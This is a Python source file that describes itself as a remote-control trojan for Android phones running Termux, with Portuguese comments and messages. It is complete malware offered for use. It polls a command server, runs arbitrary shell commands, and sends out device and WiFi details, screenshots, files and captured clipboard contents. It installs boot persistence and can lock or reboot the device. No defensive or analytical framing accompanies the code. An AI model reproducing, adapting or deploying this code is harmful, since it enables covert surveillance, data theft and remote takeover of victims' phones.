"""Trojan de controlo remoto para Android (Termux).

Corre no Android com Termux. Cada telemovel gera um id proprio
e liga-se ao servidor web para receber tarefas.

Precisa no Termux:
  pkg install python termux-api
E a app Termux:API (F-Droid). Para ficheiros: termux-setup-storage.

Tipos de tarefa: shell, info, wifi, screenshot, download, upload,
keylog (start/stop/get/clear), persist, popup, power.

Configurar SERVER_URL com o endereco do servidor.
"""

import base64
import json
import os
import platform
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
import urllib.request
import uuid

SERVER_URL = "http://127.0.0.1:8080"  # trocar pelo endereco publico
ID_FILE = os.path.join(os.path.expanduser("~"), ".trojan_id")

clip_buf = []
clip_running = False
last_clip = None


def get_id():
    try:
        with open(ID_FILE) as f:
            cid = f.read().strip()
            if cid:
                return cid
    except OSError:
        pass
    cid = uuid.uuid4().hex[:12]
    try:
        with open(ID_FILE, "w") as f:
            f.write(cid)
    except OSError:
        pass
    return cid


def http_json(url, data=None, timeout=40):
    body = None
    headers = {}
    if data is not None:
        body = json.dumps(data).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=body, headers=headers)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return json.loads(resp.read().decode())


def run_command(cmd, timeout=25):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout)
        return (r.stdout + r.stderr).decode(errors="replace")
    except subprocess.TimeoutExpired:
        return "Tempo esgotado."
    except Exception as e:
        return str(e)


def prop(name):
    try:
        r = subprocess.run(["getprop", name], capture_output=True, timeout=5)
        return r.stdout.decode(errors="replace").strip()
    except Exception:
        return ""


def termux_cmd(name):
    return shutil.which(name)


def device_name():
    model = prop("ro.product.model") or prop("ro.product.device")
    if model:
        return "Android " + model
    return "Android"


def task_info():
    lines = [
        "Sistema: Android " + (prop("ro.build.version.release") or "?"),
        "Modelo: " + (prop("ro.product.model") or "?"),
        "Marca: " + (prop("ro.product.brand") or "?"),
        "Dispositivo: " + (prop("ro.product.device") or "?"),
        "Nome: " + (prop("net.hostname") or "?"),
        "Termux: " + ("sim" if "com.termux" in os.environ.get("PREFIX", "") else "?"),
        "Python: " + sys.version.split()[0],
    ]
    if termux_cmd("termux-battery-status"):
        try:
            r = subprocess.run(["termux-battery-status"], capture_output=True, timeout=10)
            b = json.loads(r.stdout.decode(errors="replace"))
            lines.append("Bateria: " + str(b.get("percentage", "?")) + "% (" +
                         str(b.get("status", "?")) + ", " +
                         str(b.get("temperature", "?")) + " C)")
        except Exception:
            pass
    return {"output": "\n".join(lines)}


def task_wifi():
    if termux_cmd("termux-wifi-connectioninfo"):
        try:
            r = subprocess.run(["termux-wifi-connectioninfo"], capture_output=True, timeout=15)
            j = json.loads(r.stdout.decode(errors="replace"))
            if j.get("error"):
                return {"output": "WiFi: " + str(j.get("error")) +
                        " (da permissao de localizacao ao Termux)."}
            lines = [
                "Rede: " + str(j.get("ssid", "?")),
                "BSSID: " + str(j.get("bssid", "?")),
                "IP: " + str(j.get("ip", "?")),
                "Frequencia: " + str(j.get("frequency", "?")) + " MHz",
                "Velocidade: " + str(j.get("link_speed", "?")) + " Mbps",
                "Sinal: " + str(j.get("rssi", "?")) + " dBm",
            ]
            return {"output": "\n".join(lines)}
        except Exception as e:
            return {"output": "Erro WiFi: " + str(e)}
    return {"output": run_command("ip -4 addr 2>/dev/null || ifconfig 2>/dev/null") or
            "WiFi: instala termux-api (pkg install termux-api)."}


def expand_path(path):
    return os.path.expanduser(path)


def task_screenshot():
    out = os.path.join(tempfile.gettempdir(), "shot.png")
    try:
        if os.path.exists(out):
            os.remove(out)
    except OSError:
        pass
    ok = False
    for tool in (["screencap", "-p", out], ["termux-screenshot", out]):
        try:
            if subprocess.run(tool, capture_output=True, timeout=15).returncode == 0 \
                    and os.path.exists(out):
                ok = True
                break
        except FileNotFoundError:
            continue
        except Exception:
            continue
    if not ok:
        return {"output": "Screenshot falhou. Tenta instalar termux-api ou usar Android 10+."}
    try:
        with open(out, "rb") as f:
            data = f.read()
        if not data:
            return {"output": "Screenshot vazio."}
        return {"image": base64.b64encode(data).decode(), "output": "ok"}
    except OSError as e:
        return {"output": "Screenshot falhou: " + str(e)}


def task_download(path):
    path = expand_path(path)
    with open(path, "rb") as f:
        data = f.read()
    return {"name": os.path.basename(path), "data": base64.b64encode(data).decode(),
            "output": "ok"}


def task_upload(path, data):
    path = expand_path(path)
    folder = os.path.dirname(path)
    if folder:
        os.makedirs(folder, exist_ok=True)
    with open(path, "wb") as f:
        f.write(base64.b64decode(data))
    return {"output": "Ficheiro gravado em " + path}


def clip_loop():
    global last_clip
    while clip_running:
        try:
            r = subprocess.run(["termux-clipboard-get"], capture_output=True, timeout=5)
            t = r.stdout.decode(errors="replace").strip()
        except Exception:
            t = ""
        if t and t != last_clip:
            last_clip = t
            clip_buf.append(t)
            if len(clip_buf) > 200:
                del clip_buf[:100]
        time.sleep(1.5)


def task_keylog(action):
    global clip_running, clip_buf, last_clip
    if not termux_cmd("termux-clipboard-get"):
        return {"output": "Keylog: instala termux-api (pkg install termux-api)."}
    if action == "start":
        if not clip_running:
            clip_buf = []
            last_clip = None
            clip_running = True
            threading.Thread(target=clip_loop, daemon=True).start()
        return {"output": "Keylog ligado (apanha o que o utilizador copia)."}
    if action == "stop":
        clip_running = False
        return {"output": "Keylog parado."}
    if action == "get":
        return {"output": "\n".join(clip_buf) or "(vazio)"}
    if action == "clear":
        clip_buf = []
        return {"output": "Limpado."}
    return {"output": "Acao desconhecida."}


def task_persist():
    bootdir = os.path.expanduser("~/.termux/boot")
    os.makedirs(bootdir, exist_ok=True)
    py = shutil.which("python") or shutil.which("python3") or "python"
    script = os.path.join(bootdir, "trojan.sh")
    content = (
        "#!/data/data/com.termux/files/usr/bin/sh\n"
        "termux-wake-lock\n"
        f"exec {py} '{os.path.abspath(__file__)}'\n"
    )
    with open(script, "w") as f:
        f.write(content)
    try:
        os.chmod(script, 0o755)
    except OSError:
        pass
    return {"output": "Persistencia instalada em ~/.termux/boot/trojan.sh. "
                      "Instala a app Termux:Boot (F-Droid) e abre-a uma vez."}


def task_popup(text):
    text = text or "Ola!"
    if termux_cmd("termux-notification"):
        try:
            subprocess.run(["termux-notification", "--title", "Aviso",
                            "--content", text], capture_output=True, timeout=10)
            return {"output": "Notificacao enviada."}
        except Exception as e:
            return {"output": "Erro popup: " + str(e)}
    if termux_cmd("termux-toast"):
        try:
            subprocess.run(["termux-toast", text], capture_output=True, timeout=10)
            return {"output": "Aviso mostrado (toast)."}
        except Exception as e:
            return {"output": "Erro popup: " + str(e)}
    return {"output": "Popup: instala termux-api (pkg install termux-api)."}


def task_power(action):
    if action == "lock":
        r = subprocess.run(["input", "keyevent", "26"], capture_output=True, timeout=10)
        if r.returncode == 0:
            return {"output": "Ecra desligado/bloqueado."}
        return {"output": "Erro: " + r.stderr.decode(errors="replace")}
    if action in ("restart", "shutdown"):
        cmds = (["reboot"] if action == "restart" else ["reboot", "-p"])
        try:
            r = subprocess.run(cmds, capture_output=True, timeout=10)
            if r.returncode == 0:
                return {"output": "Acao enviada: " + action}
            return {"output": ("Precisa de root para " + action + ". " +
                               r.stderr.decode(errors="replace")).strip()}
        except Exception as e:
            return {"output": "Erro: " + str(e)}
    return {"output": "Acao desconhecida: " + str(action)}


def handle(task):
    t = task.get("type", "shell")
    if t == "shell":
        return {"output": run_command(task.get("cmd", ""))}
    if t == "popup":
        return task_popup(task.get("text", ""))
    if t == "power":
        return task_power(task.get("action", ""))
    if t == "info":
        return task_info()
    if t == "wifi":
        return task_wifi()
    if t == "screenshot":
        return task_screenshot()
    if t == "download":
        return task_download(task.get("path", ""))
    if t == "upload":
        return task_upload(task.get("path", ""), task.get("data", ""))
    if t == "keylog":
        return task_keylog(task.get("action", "get"))
    if t == "persist":
        return task_persist()
    return {"output": "Tipo desconhecido: " + str(t)}


def main():
    base = SERVER_URL.rstrip("/")
    cid = get_id()
    name = device_name()
    query = urllib.parse.urlencode({"client": cid, "name": name})

    while True:
        try:
            j = http_json(base + "/api/next?" + query, timeout=30)
        except Exception:
            time.sleep(3)
            continue
        task = j.get("task")
        if not task:
            continue
        try:
            result = handle(task)
        except Exception as e:
            result = {"output": "Erro: " + str(e)}
        try:
            http_json(base + "/api/result?" + query, {"result": result}, timeout=15)
        except Exception:
            time.sleep(3)
            continue


if __name__ == "__main__":
    main()

